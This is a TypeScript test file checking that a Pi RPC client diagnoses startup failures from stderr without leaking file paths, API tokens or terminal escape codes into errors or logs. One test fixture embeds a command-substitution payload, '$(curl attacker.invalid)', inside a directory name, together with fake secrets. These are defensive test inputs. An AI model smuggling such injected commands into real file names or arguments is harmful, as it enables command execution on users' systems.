import * as NodeServices from "@effect/platform-node/NodeServices";
import { assert, describe, it } from "@effect/vitest";
import { knownProviderFailureMessage } from "@t3tools/provider-core/server/failure";
import * as Cause from "effect/Cause";
import * as Deferred from "effect/Deferred";
import * as Effect from "effect/Effect";
import * as Layer from "effect/Layer";
import * as Logger from "effect/Logger";
import * as Queue from "effect/Queue";
import * as Sink from "effect/Sink";
import * as Stream from "effect/Stream";
import * as ChildProcessSpawner from "effect/process/ChildProcessSpawner";

import {
  diagnosePiStartupStderr,
  makePiRpcConnection,
  MAX_PI_STARTUP_STDERR_CHARS,
  PiStartupExitError,
} from "./rpc.ts";

const FAKE_PID = 2_000_000_000;

function makeHandle(options: {
  readonly exitCode: Effect.Effect<ChildProcessSpawner.ExitCode>;
  readonly stdout?: Stream.Stream<Uint8Array>;
  readonly stderr: Stream.Stream<Uint8Array>;
}) {
  return ChildProcessSpawner.makeHandle({
    pid: ChildProcessSpawner.ProcessId(FAKE_PID),
    exitCode: options.exitCode,
    exitStatus: Effect.map(options.exitCode, (code) => ({ _tag: "Exited", code })),
    isRunning: Effect.succeed(true),
    kill: () => Effect.void,
    unref: Effect.succeed(Effect.void),
    stdin: Sink.drain,
    stdout: options.stdout ?? Stream.empty,
    stderr: options.stderr,
    all: Stream.empty,
    getInputFd: () => Sink.drain,
    getOutputFd: () => Stream.empty,
  });
}

describe("diagnosePiStartupStderr", () => {
  it("diagnoses untrusted mise config with ANSI escapes without leaking paths or secrets", () => {
    const raw =
      "\u001b[31mmise\u001b[0m \u001b[1;31mERROR\u001b[0m Config files in /tmp/evil-$(curl attacker.invalid)/mise.toml are not trusted.\n" +
      "API_KEY=sk-secret-value\n" +
      "\u001b]0;malicious-title\u0007";
    const diagnosis = diagnosePiStartupStderr(raw, 1);
    assert.isDefined(diagnosis);
    assert.instanceOf(diagnosis, PiStartupExitError);
    assert.equal(diagnosis.diagnosis, "mise_untrusted");
    assert.equal(diagnosis.exitCode, 1);
    assert.include(diagnosis.message, "mise trust");
    assert.notInclude(diagnosis.message, "attacker.invalid");
    assert.notInclude(diagnosis.message, "API_KEY");
    assert.notInclude(diagnosis.message, "sk-secret-value");
    assert.notInclude(diagnosis.message, "\u001b");
  });

  it("diagnoses missing mise shim tool version", () => {
    const diagnosis = diagnosePiStartupStderr(
      "mise ERROR No version is set for shim: pi. Run `mise use -g pi@latest`\n",
      1,
    );
    assert.isDefined(diagnosis);
    assert.equal(diagnosis.diagnosis, "mise_missing_tool_version");
  });

  it("diagnoses permission denied startup errors", () => {
    for (const sample of [
      "sh: 1: /usr/local/bin/pi: Permission denied\n",
      "Error: EACCES: permission denied, open '/private/path'\n",
      "Operation not permitted (os error 1)\n",
    ]) {
      const diagnosis = diagnosePiStartupStderr(sample, 126);
      assert.isDefined(diagnosis);
      assert.equal(diagnosis.diagnosis, "permission_denied");
      assert.notInclude(diagnosis.message, "/private/path");
    }
  });

  it("diagnoses command not found startup errors", () => {
    for (const sample of [
      "sh: 1: pi: not found\n",
      "bash: pi: command not found\n",
      "env: 'node': No such file or directory\n",
      "Error: spawn pi ENOENT\n",
    ]) {
      const diagnosis = diagnosePiStartupStderr(sample, 127);
      assert.isDefined(diagnosis);
      assert.equal(diagnosis.diagnosis, "command_not_found");
    }
  });

  it("diagnoses broken Node.js startup errors", () => {
    for (const sample of [
      "Error [ERR_MODULE_NOT_FOUND]: Cannot find package '@earendil-works/pi-coding-agent'\n",
      "Error: Cannot find module '/secret/path/index.js'\n",
      "bash: /usr/bin/pi: /usr/bin/env: bad interpreter: No such file or directory\n",
    ]) {
      const diagnosis = diagnosePiStartupStderr(sample, 1);
      assert.isDefined(diagnosis);
      assert.equal(diagnosis.diagnosis, "node_exec_failed");
      assert.notInclude(diagnosis.message, "/secret/path");
    }
  });

  it("returns undefined for unrecognized stderr or non-failure exit codes", () => {
    assert.isUndefined(diagnosePiStartupStderr("API_KEY=super-secret\nrandom crash\n", 1));
    assert.isUndefined(
      diagnosePiStartupStderr("mise ERROR Config files in /repo/mise.toml are not trusted.\n", 0),
    );
    assert.isUndefined(
      diagnosePiStartupStderr(
        "mise ERROR Config files in /repo/mise.toml are not trusted.\n",
        undefined,
      ),
    );
  });

  it("bounds inspection to the first 4 KiB of stderr", () => {
    const withinLimit =
      "mise ERROR Config files in /repo/mise.toml are not trusted.\n" +
      "x".repeat(MAX_PI_STARTUP_STDERR_CHARS * 2);
    assert.equal(diagnosePiStartupStderr(withinLimit, 1)?.diagnosis, "mise_untrusted");

    const pastLimit =
      "x".repeat(MAX_PI_STARTUP_STDERR_CHARS) +
      "\nmise ERROR Config files in /repo/mise.toml are not trusted.\n";
    assert.isUndefined(diagnosePiStartupStderr(pastLimit, 1));
  });
});

describe("makePiRpcConnection startup stderr diagnosis", () => {
  it.effect(
    "attaches a curated PiStartupExitError on early nonzero exit without leaking secrets or paths",
    () => {
      const logged: Array<unknown> = [];
      const logCapture = Logger.make<unknown, void>(({ message }) => {
        logged.push(message);
      });

      return Effect.gen(function* () {
        const stderrReady = yield* Deferred.make<void>();
        const stderrStream = Stream.fromEffect(
          Deferred.await(stderrReady).pipe(
            Effect.as(
              new TextEncoder().encode(
                "\u001b[31mmise ERROR\u001b[0m Config files in /home/secret-user/worktree/mise.toml are not trusted.\n" +
                  "TOKEN=ghp_supersecret1234567890\n",
              ),
            ),
          ),
        );
        const spawner = ChildProcessSpawner.make(() =>
          Effect.succeed(
            makeHandle({
              exitCode: Effect.succeed(ChildProcessSpawner.ExitCode(1)),
              stderr: stderrStream,
            }),
          ),
        );
        const connection = yield* makePiRpcConnection({
          command: "pi",
          args: ["--mode", "rpc"],
          cwd: undefined,
          env: {},
        }).pipe(Effect.provideService(ChildProcessSpawner.ChildProcessSpawner, spawner));

        yield* Deferred.succeed(stderrReady, undefined);
        const error = yield* Queue.take(connection.events).pipe(Effect.flip);
        assert.equal(error._tag, "PiRpcError");
        assert.equal(error.operation, "read");
        assert.instanceOf(error.cause, PiStartupExitError);
        assert.equal(error.cause.diagnosis, "mise_untrusted");
        const known = knownProviderFailureMessage(error);
        assert.isDefined(known);
        assert.include(known, "mise trust");
        assert.include(error.detail ?? "", known);

        const serializedLogs = JSON.stringify(logged);
        for (const forbidden of [
          "secret-user",
          "ghp_supersecret1234567890",
          "TOKEN=",
          "/home/secret-user",
        ]) {
          assert.notInclude(error.detail ?? "", forbidden);
          assert.notInclude(error.message, forbidden);
          assert.notInclude(known, forbidden);
          assert.notInclude(serializedLogs, forbidden);
        }
      }).pipe(
        Effect.scoped,
        Effect.provide(
          Layer.merge(NodeServices.layer, Logger.layer([logCapture], { mergeWithExisting: false })),
        ),
      );
    },
  );

  it.effect(
    "releases the startup stderr buffer after the first valid RPC record and skips diagnosis on later exit",
    () =>
      Effect.gen(function* () {
        const stdout = yield* Queue.unbounded<Uint8Array, Cause.Done>();
        const stderr = yield* Queue.unbounded<Uint8Array, Cause.Done>();
        const exitCode = yield* Deferred.make<ChildProcessSpawner.ExitCode>();
        const spawner = ChildProcessSpawner.make(() =>
          Effect.succeed(
            makeHandle({
              exitCode: Deferred.await(exitCode),
              stdout: Stream.fromQueue(stdout),
              stderr: Stream.fromQueue(stderr),
            }),
          ),
        );
        const connection = yield* makePiRpcConnection({
          command: "pi",
          args: ["--mode", "rpc"],
          cwd: undefined,
          env: {},
        }).pipe(Effect.provideService(ChildProcessSpawner.ChildProcessSpawner, spawner));

        // Emit a valid RPC record so the process is past startup.
        yield* Queue.offer(stdout, new TextEncoder().encode('{"type":"ready"}\n'));
        const firstEvent = yield* Queue.take(connection.events);
        assert.equal(firstEvent["type"], "ready");

        // Now emit a whitelisted startup pattern on stderr and crash with exit code 1.
        yield* Queue.offer(
          stderr,
          new TextEncoder().encode("mise ERROR Config files in /repo/mise.toml are not trusted.\n"),
        );
        yield* Queue.end(stderr);
        yield* Deferred.succeed(exitCode, ChildProcessSpawner.ExitCode(1));
        yield* Queue.end(stdout);

        const error = yield* Queue.take(connection.events).pipe(Effect.flip);
        assert.equal(error._tag, "PiRpcError");
        assert.equal(error.operation, "read");
        assert.equal(error.detail, "pi process exited with code 1");
        assert.isUndefined(error.cause);
        assert.isUndefined(knownProviderFailureMessage(error));
      }).pipe(Effect.scoped, Effect.provide(NodeServices.layer)),
  );

  it.effect("drops startup stderr bytes beyond the 4 KiB cap", () =>
    Effect.gen(function* () {
      const filler = new TextEncoder().encode("a".repeat(MAX_PI_STARTUP_STDERR_CHARS));
      const trailingPattern = new TextEncoder().encode(
        "\nmise ERROR Config files in /repo/mise.toml are not trusted.\n",
      );
      const spawner = ChildProcessSpawner.make(() =>
        Effect.succeed(
          makeHandle({
            exitCode: Effect.succeed(ChildProcessSpawner.ExitCode(1)),
            stderr: Stream.fromIterable([filler, trailingPattern]),
          }),
        ),
      );
      const connection = yield* makePiRpcConnection({
        command: "pi",
        args: ["--mode", "rpc"],
        cwd: undefined,
        env: {},
      }).pipe(Effect.provideService(ChildProcessSpawner.ChildProcessSpawner, spawner));

      const error = yield* Queue.take(connection.events).pipe(Effect.flip);
      assert.equal(error._tag, "PiRpcError");
      assert.equal(error.detail, "pi process exited with code 1");
      assert.isUndefined(error.cause);
    }).pipe(Effect.scoped, Effect.provide(NodeServices.layer)),
  );
});
